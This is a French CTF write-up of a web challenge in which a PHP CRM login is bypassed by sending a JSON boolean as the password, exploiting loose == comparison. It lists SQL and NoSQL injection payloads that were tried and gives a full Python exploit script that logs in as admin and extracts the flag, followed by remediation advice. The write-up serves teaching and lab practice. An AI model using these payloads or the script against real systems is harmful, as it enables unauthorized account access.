---
title: "Hack The Holidays CTF 2026 : RelationWho (Web, Type Juggling PHP)"
description: "Une page de connexion contournée en envoyant autre chose qu'une chaîne comme mot de passe."
date: 2026-12-28 20:20:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, authentication-bypass, type-juggling, php]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Contournement d'authentification (type juggling PHP) |
| **Difficulté** | Easy (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{6795e4b73caa2beb30ba9ec2060f3c09}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Contournement d'authentification par type juggling PHP

**Présentation.** RelationWho (application « Relately ») est un CRM interne avec une page de connexion exposée sur Internet. Le briefing invite clairement à commencer par le login. Le pseudo de l'auteur du challenge, @dracula, est un clin d'oeil (vampire, SQL, « injection »), mais la vraie faille est ailleurs.

**Reconnaissance.** La page de login soumet, via le JavaScript `login.js`, un corps JSON à une API PHP :

```js
fetch("/api/login.php", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  credentials: "include",
  body: JSON.stringify({ username: u, password: p }),
});
```

![Le flux de login](/assets/img/posts/hack-the-holidays-2026/relationwho/fig1_login.png){: .shadow .rounded-10 }

Points clés : backend PHP (`/api/login.php`), entrée en JSON, réponse `{ok:bool, error}`. Les pages internes (`/dashboard.php`, `/contacts.php`, `/settings.php`) redirigent vers le login tant qu'on n'est pas authentifié. On teste d'abord les classiques : SQLi (`' OR '1'='1' -- `, UNION, blind temporel avec `SLEEP`), aucun effet, pas d'erreur, pas de délai ; injection NoSQL via objets JSON (`{"$ne":null}`), échec aussi. Le login n'est donc ni SQLi ni NoSQL. Il faut penser PHP.

**La vulnérabilité : type juggling PHP.** Comme l'entrée est du JSON, on peut envoyer pour `password` autre chose qu'une chaîne : un booléen, un nombre, un tableau. PHP est tristement connu pour ses comparaisons lâches (`==`) et le type juggling. Si le code de vérification ressemble à :

```php
if ($input_password == $stored_password) { /* connecte */ }
```

alors, en PHP, `true == "n_importe_quelle_chaine_non_vide"` vaut `true`. On envoie donc `password: true` (booléen JSON) : la comparaison lâche entre `true` et le hash/mot de passe stocké (une chaîne non vide) est vraie, et on est authentifié sans connaître le mot de passe. En testant quelques noms d'utilisateur usuels, `admin` fonctionne :

```json
{"username": "admin", "password": true}   ->   {"ok": true}
```

![Bypass par type juggling](/assets/img/posts/hack-the-holidays-2026/relationwho/fig2_bypass.png){: .shadow .rounded-10 }

C'est un contournement d'authentification par type juggling (CWE-697 : comparaison incorrecte).

**Capture du flag.** Une fois connecté en admin (Alex Okafor), la session PHP (`PHPSESSID`) donne accès aux pages internes. En les parcourant, le flag se trouve sur `/settings.php` :

![Accès admin et flag](/assets/img/posts/hack-the-holidays-2026/relationwho/fig3_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{6795e4b73caa2beb30ba9ec2060f3c09}`

### Exploit final (script A vers Z)

`exploit.py` envoie `POST /api/login.php` avec `{"username":"admin","password":true}`, conserve le cookie de session, puis lit `/settings.php` pour extraire le flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "RelationWho" (Hack The Holiday's 2026, EASY, 100 pts)
------------------------------------------------------------------------------
CRM "Relately". Le login (POST /api/login.php) accepte du JSON {username,password}
et compare le mot de passe de maniere LACHE (==) en PHP. En envoyant
password = true (booleen JSON), la comparaison lache true == <hash> vaut true
=> bypass d'authentification (type juggling). On se connecte en admin et le
flag est sur /settings.php.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def main():
    # Type juggling : password booleen true -> comparaison lache cote PHP
    r = S.post(BASE + "/api/login.php",
               json={"username": "admin", "password": True}, timeout=20)
    print("[*] login admin / password=true ->", r.text.strip())

    # session etablie (cookie PHPSESSID) -> on lit les pages internes
    for p in ["/settings.php", "/dashboard.php", "/contacts.php"]:
        t = S.get(BASE + p, timeout=20).text
        m = re.search(r"WEBVERSE\{[^}]+\}", t)
        print(f"[*] {p:<16} -> {'FLAG!' if m else 'ok'}")
        if m:
            print("\n[+] FLAG :", m.group(0)); return
    print("[-] flag non trouve")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le login est une API PHP qui reçoit un JSON `{username, password}`. Il résiste aux injections SQL et NoSQL, mais comme l'entrée est typée (JSON), on peut envoyer `password` sous forme de booléen. Le code PHP compare le mot de passe avec l'opérateur lâche `==` ; `true == "<chaine non vide>"` est vrai en PHP. En envoyant `{"username":"admin","password":true}`, on est authentifié comme admin sans mot de passe. La session obtenue donne accès aux pages internes, et le flag est sur `/settings.php`.

**La logique derrière le challenge.** La faille est un type juggling PHP menant à un contournement d'authentification (CWE-697 / CWE-287). Le pseudo « @dracula » et l'allure du login orientent volontairement vers la SQLi (fausse piste) ; la vraie cause est l'acceptation d'une entrée non typée (JSON permet booléens/tableaux) combinée à une comparaison lâche `==`. En PHP, `true == "x"`, `0 == "abc"` (anciennes versions), `"0e123" == "0e456"` (hashes « magiques ») sont autant de pièges classiques. Le challenge rappelle qu'une vérification de mot de passe mal écrite peut être contournée sans jamais toucher à la base de données.

**Comment corriger les failles.** La vérification du mot de passe doit utiliser des comparaisons strictes et sûres : `password_verify($input, $hash)` (qui attend une chaîne et effectue une comparaison en temps constant), jamais `==` ni même `===` sur des hashes bruts. Il faut aussi valider/typer les entrées : rejeter toute valeur de `username`/`password` qui n'est pas une chaîne (`is_string(...)`), ce qui neutralise d'emblée l'envoi de booléens ou de tableaux via JSON. En défense en profondeur : hacher les mots de passe avec `password_hash()` (bcrypt/argon2), limiter les tentatives (anti-bruteforce), et ne pas placer le flag/secret directement lisible dans une page d'administration, de sorte que même si l'authentification cédait, le secret ne serait pas servi en clair.

---

*Challenge résolu par **0xR3v3ng3r***
